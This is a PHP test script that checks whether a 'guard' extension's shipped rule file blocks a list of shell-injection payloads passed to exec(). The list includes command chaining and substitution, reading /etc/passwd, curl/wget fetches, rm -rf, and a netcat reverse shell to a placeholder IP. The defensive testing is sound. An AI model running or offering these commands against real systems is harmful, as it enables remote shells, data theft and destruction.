<?php
// Verifies the shipped hardened rules.conf blocks common payload shapes.
//
// Requires:
//   -d guard.mode=block_pattern
//   -d guard.rules_file=<path to the shipped rules.conf>
//   -d guard.policy_owner=<uid>
//   -d guard.policy_group=<gid>

if (!extension_loaded('guard')) {
    echo "SKIP: guard not loaded\n";
    exit(0);
}

$rules_path = ini_get('guard.rules_file');
if (!$rules_path || !is_readable($rules_path) || filesize($rules_path) === 0) {
    echo "FAIL: rules file not readable at '"
        . var_export($rules_path, true) . "'\n";
    exit(1);
}

$payloads = [
    "echo hi; id",
    "echo hi && cat /etc/passwd",
    "echo `whoami`",
    'echo $(id)',
    "curl http://x",
    "wget http://x",
    "nc -e /bin/sh 1.2.3.4 4444",
    "rm -rf /tmp/x",
    "python3 -c 'import os'",
    "echo hi\nid",
    "echo hi | base64",
];

$blocked = 0;
foreach ($payloads as $p) {
    try { exec($p); } catch (Throwable $e) { $blocked++; }
}

$total = count($payloads);
echo $blocked === $total
    ? "PASS: all $total default-rule payloads blocked\n"
    : "FAIL: $blocked/$total default-rule payloads blocked\n";
exit($blocked === $total ? 0 : 1);